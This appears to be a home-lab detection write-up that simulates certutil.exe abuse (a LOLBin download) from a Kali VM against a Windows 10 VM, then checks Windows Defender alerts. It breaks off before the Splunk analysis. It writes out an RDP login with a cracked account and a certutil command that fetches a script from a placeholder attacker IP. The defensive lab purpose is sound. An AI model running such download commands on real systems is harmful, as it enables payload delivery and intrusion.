# LOLBin Abuse Attempt Detection
*  Using `certutil.exe`

<br><br>

| Category | Details |
| :--- | :--- |
| **MITRE ATT&CK** | [T1105: Ingress Tool Transfer](https://attack.mitre.org/techniques/T1105/) & [T1218: System Binary Proxy Execution](https://attack.mitre.org/techniques/T1218/) |
| **Tactic** | Defense Evasion / Command and Control |
| **Attacker** | Kali Linux VM (`192.168.20.12`) |
| **Target** | Windows 10 VM (`192.168.20.13`) |
| **Log Source** | Sysmon (`index=sysmon`), Windows Defender Operational Log (`index=wineventlog`) |
| **Main Events** | Sysmon ID 1 (Process Creation), ID 3 (Network Connection); Windows Defender ID 1116 (**Defender Detected a threat**), Windows Defender ID 1117 (**Defender Successfully Took Action on a threat**) |

<br><br>

## Summary
From initial access of RDP through brute force/powershell attacks, used `certutil.exe` to download a file through command line interface from the Kali Linux VM instead of a PowerShell or browser download. `certutil.exe` is a legit built-in Windows command line utility.
* A "LOLBin" (Living-Off-the-Land Binary) is a trusted, built-in operating systems utility that attackers re-use maliciously to do something it wasn't designed for. In this case the attacker is attempting to use `certutil.exe` to download a file remotely . 
* LOLBin Abuse is popular amongst attackers due to being able to run attacks covertly under already-built in tools from the operating system, instead of having attacks be more noticeable with custom commands/malware.
* Reference for this LOLBin Abuse attack comes from the [LOLBAS project](https://lolbas-project.github.io/)

<br><br>

## Before Running...
* **Ensure Sysmon is running** (`index=sysmon`, check [Project Setup](../setup.md), Part 5)
    * In PowerShell:
 ```bash
        Get-Service Sysmon64
```
* **Confirm Sysmon is sending log data to Splunk**, (check [Project Setup](../setup.md), Add-ons/Splunk Universal Forwarder)
* **Confirm a working RDP session** to the Windows VM using the account cracked (`trant`) via methods within the brute force detection

## Attack Simulation

### Reboot the Web Server in Kali Linux:
```bash
cd ~/web && python3 -m http.server 8080
```
| Script | What it does |
| :--- | :--- |
| `cd ~/web` | Changes directory to `web` from the home folder |
| `&&` | Execute the command after this, **only** if the first one works |
| `python3 -m http.server 8080` |  Launches a Python built-in server on TCP port 8080 to serve files over | 

![Booting up Kali Web Server](../images/LOLbin_webserver.png)

<br><br>

### RDP into the Victim Machine Again:
```
xfreerdp3 /v:<Victim_IP> /u:<Victim Account Name> /cert:ignore +clipboard
```

Reference [suspicious_powershell_detection.md](Detections\suspicious_powershell_detection.md), in **"RDP into the Victim Machine"** for command breakdown.

![RDP into the victim machine again](../images/LOLbin-rdp-login.png)

<br><br>

### Attempt to download `update.ps1` using `certutil.exe` inside Windows 10 Command Prompt:
```
certutil.exe -urlcache -split -f http://<Attacker_IP>:8080/update.ps1 payload.ps1
```
| Script | What it does |
| :--- | :--- |
| `certutil.exe` | A built-in Windows utility used for managing certificates (and not for downlaoding files) |
| `-urlcache` | `certutil.exe`'s web cache feature which keeps file copies retrieved from the web |
| `-split` | 'Splits' out certain parts of the certificate data which means it saves them to files, which is a method to have the payload downloaded to disk with it. |
| `-f` | Means to download even if there's a copy saved (**force**) |
| `http://<Attacker_IP>:8080/update.ps1` | Location from Kali web server, where the file is located |
| `payload.ps1` | Name of file attempted to be downloaded to Windows 10 VM disk | 

<br>

**Results:**
![Certutil Abuse Blocked by Windows Security](../images/RDP-window-cmd-attempt.png)
* This shows that the command was **blocked by Windows Security**, recognizing the attack, and replying `Access is Denied`

* **Windows Security Notification sent right after attack command:**

<br>

![Windows Security Notification of LOLBin Abuse](../images/windows-security-notification.png)
* Reads **Threats found** 

<br><br>

## Detection

### Confirm that Windows Defender Recorded the Attack:
* Go to **Windows Security → Virus & threat protection → Protection history**
    * Click on latest entry to see if the attack was picked up:
![Windows Security Protection History](../images/windows-security-threat-history.png)
* This reads **"The program is dangerous and executes commmands from an attacker"**
* Also states that the **status of the attack** is `Removed`
* Reveals the entire **LOLBin Abuse command**

<br><br>

### Checking if Sysmon logged this Attempt in Splunk:



